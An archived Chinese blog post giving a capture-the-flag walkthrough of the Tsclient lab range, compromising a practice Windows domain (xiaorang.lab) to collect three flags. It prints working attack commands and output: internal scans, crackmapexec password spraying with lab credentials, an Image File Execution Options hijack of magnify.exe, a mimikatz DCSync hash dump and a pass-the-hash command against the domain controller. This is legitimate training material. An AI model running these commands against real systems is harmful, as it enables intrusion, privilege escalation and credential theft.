---
title: 春秋云镜Tsclient
author: Rufeii
blog_name: Rufeii
blog_url: https://rufeii.github.io/
source_url: https://rufeii.github.io/2025/12/16/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9CTsclient
published_at: '2025-12-16'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: fscan漏扫一下 MDUT数据库连接工具连接一下，没权限，上传一个甜土豆提权 提示用户会话，先上线cs shell query user || qwinsta 查看当前在线用户 尝试进程注入，成功获取，net use查看共享
  下面有个凭证 开始收集内网信息，上传fscan 同时搭建好隧道开始打内网，拿刚刚的账号密码去...
license: 版权归原作者所有
content_hash: sha256:8be78aa57ca72280c13745208fb84c6347d437533d1be38b729ddfd86228718c
---

> **原文标题**：春秋云镜Tsclient
> **作者 / 博客**：Rufeii（[Rufeii](https://rufeii.github.io/)）
> **原文链接**：<https://rufeii.github.io/2025/12/16/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9CTsclient>
> **发布日期**：2025-12-16 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 外网打点

fscan漏扫一下

![image-20251216231654859](./images/01.webp)

MDUT数据库连接工具连接一下，没权限，上传一个甜土豆提权

![image-20251217102350753](./images/02.webp)

## 内网打点

提示用户会话，先上线cs

`shell query user || qwinsta`

查看当前在线用户

![image-20251216233252828](./images/03.webp)

尝试进程注入，成功获取，`net use`查看共享

![image-20251216233823396](./images/04.webp)

下面有个凭证

![image-20251216233901612](./images/05.webp)

开始收集内网信息，上传fscan

```tex
start infoscan
(icmp) Target 172.22.8.18     is alive
(icmp) Target 172.22.8.15     is alive
(icmp) Target 172.22.8.31     is alive
(icmp) Target 172.22.8.46     is alive
[*] Icmp alive hosts len is: 4
172.22.8.15:88 open
172.22.8.18:1433 open
172.22.8.46:445 open
172.22.8.31:445 open
172.22.8.15:445 open
172.22.8.18:445 open
172.22.8.46:139 open
172.22.8.31:139 open
172.22.8.15:139 open
172.22.8.18:139 open
172.22.8.46:135 open
172.22.8.31:135 open
172.22.8.15:135 open
172.22.8.18:135 open
172.22.8.46:80 open
172.22.8.18:80 open

[*] alive ports len is: 16
start vulscan

[*] NetInfo
[*]172.22.8.18
   [->]WIN-WEB
   [->]172.22.8.18
   [->]2001:0:348b:fb58:83f:175d:d89d:9280

[*] NetInfo
[*]172.22.8.15
   [->]DC01
   [->]172.22.8.15

[*] NetInfo
[*]172.22.8.31
   [->]WIN19-CLIENT
   [->]172.22.8.31

[*] NetInfo
[*]172.22.8.46
   [->]WIN2016
   [->]172.22.8.46

[*] NetBios 172.22.8.31     XIAORANG\WIN19-CLIENT
[*] NetBios 172.22.8.15     [+] DC:XIAORANG\DC01
[*] WebTitle http://172.22.8.46        code:200 len:703    title:IIS Windows Server
[*] NetBios 172.22.8.46     WIN2016.xiaorang.lab                Windows Server 2016 Datacenter 14393
[*] WebTitle http://172.22.8.18        code:200 len:703    title:IIS Windows Server
[+] mssql 172.22.8.18:1433:sa 1qaz!QAZ
```

```tex
1. 172.22.8.15 域控
2. 172.22.8.31 域内机器
3. 172.22.8.18 已拿下
4. 172.22.8.46 域内机器
```

同时搭建好隧道开始打内网，拿刚刚的账号密码去进行挨个尝试，利用kali上面的工具

```tex
┌──(root㉿kali)-[/home/kali]
└─# proxychains4 -q crackmapexec smb 172.22.8.0/24 -u 'Aldrich' -p 'Ald@rLMWuy7Z!#'
SMB         172.22.8.18     445    WIN-WEB          [*] Windows Server 2016 Datacenter 14393 x64 (name:WIN-WEB) (domain:WIN-WEB) (signing:False) (SMBv1:True)
SMB         172.22.8.15     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:xiaorang.lab) (signing:True) (SMBv1:False)
SMB         172.22.8.18     445    WIN-WEB          [-] WIN-WEB\Aldrich:Ald@rLMWuy7Z!# STATUS_LOGON_FAILURE
SMB         172.22.8.46     445    WIN2016          [*] Windows 10 / Server 2016 Build 14393 x64 (name:WIN2016) (domain:xiaorang.lab) (signing:False) (SMBv1:False)
SMB         172.22.8.31     445    WIN19-CLIENT     [*] Windows 10 / Server 2019 Build 17763 x64 (name:WIN19-CLIENT) (domain:xiaorang.lab) (signing:False) (SMBv1:False)
SMB         172.22.8.15     445    DC01             [-] xiaorang.lab\Aldrich:Ald@rLMWuy7Z!# STATUS_PASSWORD_EXPIRED
SMB         172.22.8.46     445    WIN2016          [-] xiaorang.lab\Aldrich:Ald@rLMWuy7Z!# STATUS_PASSWORD_EXPIRED
SMB         172.22.8.31     445    WIN19-CLIENT     [-] xiaorang.lab\Aldrich:Ald@rLMWuy7Z!# STATUS_PASSWORD_EXPIRED
```

有些密码过期了，没关系直接改密码即可

```tex
proxychains4 impacket-changepasswd xiaorang.lab/Aldrich:'Ald@rLMWuy7Z!#'@172.22.8.15 -newpass 'Admin@666'
```

但是只有172.22.8.46这个可以登录

![image-20251217100612264](./images/06.webp)

前面提示了镜像劫持，看看注册表权限

```tex
Get-Acl -path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" | fl *
```

![image-20251217100829220](./images/07.webp)

登录进来的用户都可修改，我们利用放大镜提权

```tex
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\magnify.exe" /v Debugger /t REG_SZ /d "C:\windows\system32\cmd.exe"
```

`type "C:\Users\Administrator\flag\flag02.txt"`拿到第二个flag

![image-20251217101034462](./images/08.webp)

然后我们做横向，先收集这台机器在域中的关系，利用bloodhound这个工具

![image-20251217101415030](./images/09.webp)

可以看到这台机器也是一台域控机器，因此我们上传猕猴桃直接抓取hash

```tex
mimikatz.exe "privilege::debug" "lsadump::dcsync /domain:xiaorang.lab /all /csv" "exit"
```

```tex
mimikatz(commandline) # lsadump::dcsync /domain:xiaorang.lab /all /csv
[DC] 'xiaorang.lab' will be the domain
[DC] 'DC01.xiaorang.lab' will be the DC server
[DC] Exporting domain 'xiaorang.lab'
502     krbtgt  3ffd5b58b4a6328659a606c3ea6f9b63        514
1000    DC01$   ca4725b5186b3a6699d56662b7a9b7c2        532480
500     Administrator   2c9d81bdcf3ec8b1def10328a7cc2f08        512
1103    WIN2016$        a1fbbb8b692fc8bc39c97e6eee719a23        16781312
1104    WIN19-CLIENT$   c043da1da4cd586619bc02ff8940d654        16781312
1105    Aldrich c7c654da31ce51cbeecfef99e637be15        512
```

之后我kali的`crackmapexec`打·哈希传递

```tex
proxychains4 crackmapexec smb 172.22.8.15 -u administrator -H 2c9d81bdcf3ec8b1def10328a7cc2f08 -d xiaorang.lab -x "type Users\Administrator\flag\flag03.txt"
```

域控，拿到第三个flag
